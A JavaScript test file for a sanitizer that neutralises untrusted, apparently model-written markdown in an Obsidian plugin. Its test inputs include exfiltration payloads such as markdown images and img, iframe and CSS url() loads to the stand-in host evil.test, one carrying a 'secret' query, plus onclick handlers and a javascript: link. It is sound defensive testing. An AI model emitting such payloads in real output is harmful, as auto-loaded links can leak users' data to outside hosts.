import './ts-resolve.mjs';
import test from 'node:test';
import assert from 'node:assert/strict';
import * as fs from 'node:fs';
import {
	MARK,
	markUntrustedMarkdown,
	mayDrawFence,
	mayDrawMath,
	unmark,
} from '../src/core/untrusted-markdown.ts';

const mark = (text) => markUntrustedMarkdown(text).replaceAll(MARK, '¤');

test('images from the web and embeds that run a note become links', () => {
	assert.equal(mark('![a](https://evil.test/?q=secret)'), '!¤[a](https://evil.test/?q=secret)');
	assert.equal(mark('![a](<https://evil.test/x>)'), '!¤[a](<https://evil.test/x>)');
	assert.equal(mark('![a](//evil.test/x.png)'), '!¤[a](//evil.test/x.png)');
	assert.equal(mark('![a](http&#58;//evil.test/x.png)'), '!¤[a](http&#58;//evil.test/x.png)');
	assert.equal(mark('![a](https\\://evil.test/x.png)'), '!¤[a](https\\://evil.test/x.png)');
	assert.equal(mark('![a](file:///share/x.png)'), '!¤[a](file:///share/x.png)');
	assert.equal(mark('![a][ref] ![ref]\n\n[ref]: https://evil.test'), '!¤[a][ref] !¤[ref]\n\n[ref]: https://evil.test');
	assert.equal(mark('![[Note]] ![[Note#Part|x]] ![[Plan.base]] ![e](Note.md)'), '!¤[[Note]] !¤[[Note#Part|x]] !¤[[Plan.base]] !¤[e](Note.md)');
	assert.equal(mark('[![a](https://evil.test/x.png)](https://ok.test)'), '[!¤[a](https://evil.test/x.png)](https://ok.test)');
});

test('images and media of the vault stay', () => {
	for (const text of [
		'![[pic.png]]',
		'![[Assets/pic 1.PNG|300]]',
		'![[talk.mp3]]',
		'![[paper.pdf#page=3]]',
		'![a](Assets/pic.png)',
		'![a|100](Assets/My%20pic.jpg "Title")',
		'![a](<Assets/My pic.jpg>)',
		'![a](data:image/png;base64,iVBORw0KGgo=)',
		'> [!note] Title',
		'Hi![x',
	]) {
		assert.equal(mark(text), text.startsWith('Hi') ? 'Hi!¤[x' : text, text);
	}
});

test('HTML that only formats text stays; anything that can load or run becomes text', () => {
	for (const text of [
		'a<br>b<br/>c<br />',
		'x<sub>2</sub> <kbd>Ctrl</kbd> <u>u</u>',
		'<details open>\n<summary>More</summary>\ntext\n</details>',
		'<div align="center"><span style="color: red">x</span></div>',
		'<a href="https://example.com/?a=1&b=2" title="t">x</a>',
		'<https://example.com/a?b=c> <mailto:a@b.c> <a@b.c>',
		'<!-- note -->',
		'1 < 2, a <= b, x <3',
	]) {
		assert.equal(mark(text), text, text);
	}
	for (const tag of [
		'<img src="https://evil.test/x">',
		'<IMG\nsrc=x>',
		'<iframe src="https://evil.test">',
		'<video poster="https://evil.test/x">',
		'<style>',
		'<svg>',
		'<input type="image" src="x">',
		'<div style="background:url(https://evil.test/x)">',
		'<div style="background:u\\72l(x)">',
		'<div style="position:fixed">',
		'<table background="https://evil.test/x">',
		'<div onclick="x()">',
		'<code class="language-dataviewjs">',
		'<a href="x" <img src=y>',
		'<br',
		'<img src=x>)',
	]) {
		assert.equal(mark(tag)[1], '¤', tag);
	}
	assert.equal(mark('[a](<img src=x>'), '[a](<¤img src=x>');
	assert.equal(mark('Array<string> and List<T>'), 'Array<¤string> and List<¤T>');
});

test('the marks come out again, and none can be brought in', () => {
	const text = 'a ![x](https://y) <img> `![z]` ```\n<b x>\n```';
	assert.equal(unmark(markUntrustedMarkdown(text)), text);
	assert.equal(markUntrustedMarkdown(`!${MARK}[a](https://evil.test)`), `!${MARK}[a](https://evil.test)`);
	assert.equal(markUntrustedMarkdown(`<${MARK}b>`), '<b>');
});

test('only diagrams, charts, and formulas that stay on this computer are drawn', () => {
	const drawn = new Set(['mermaid', 'achart']);
	assert.equal(mayDrawFence('mermaid', 'flowchart LR\n  A[One<br/>two] --> B:::x', drawn), true);
	assert.equal(mayDrawFence('achart', '{"type":"bar"}', drawn), true);
	for (const lang of ['dataviewjs', 'dataview', 'js', '', 'Mermaid']) assert.equal(mayDrawFence(lang, 'x', drawn), false, lang);
	for (const source of [
		'A["<img src=x>"]',
		'A@{ img: "https://evil.test/x" }',
		'style A fill:url(x)',
		'%%{init: {"themeCSS": "@import x"}}%%',
		'<%+* x() %>',
		'[k:: ![x](y)]',
	]) {
		assert.equal(mayDrawFence('mermaid', source, drawn), false, source);
	}
	assert.equal(mayDrawMath('\\frac{a}{b} \\\\ x<y, f: A \\to B'), true);
	for (const source of ['\\href{javascript:x}{y}', '\\style{background:url(x)}{y}', '<%+* x() %>', 'k:: v']) {
		assert.equal(mayDrawMath(source), false, source);
	}
});

test('what the model writes is rendered in one place only', () => {
	const dir = new URL('../src/', import.meta.url);
	const direct = fs
		.readdirSync(dir, { recursive: true })
		.filter((file) => file.endsWith('.ts'))
		.filter((file) => /MarkdownRenderer\s*\.\s*render/.test(fs.readFileSync(new URL(file.replaceAll('\\', '/'), dir), 'utf8')))
		.map((file) => file.replaceAll('\\', '/'));
	assert.deepEqual(direct, ['obsidian/views/untrusted-markdown.ts']);
});
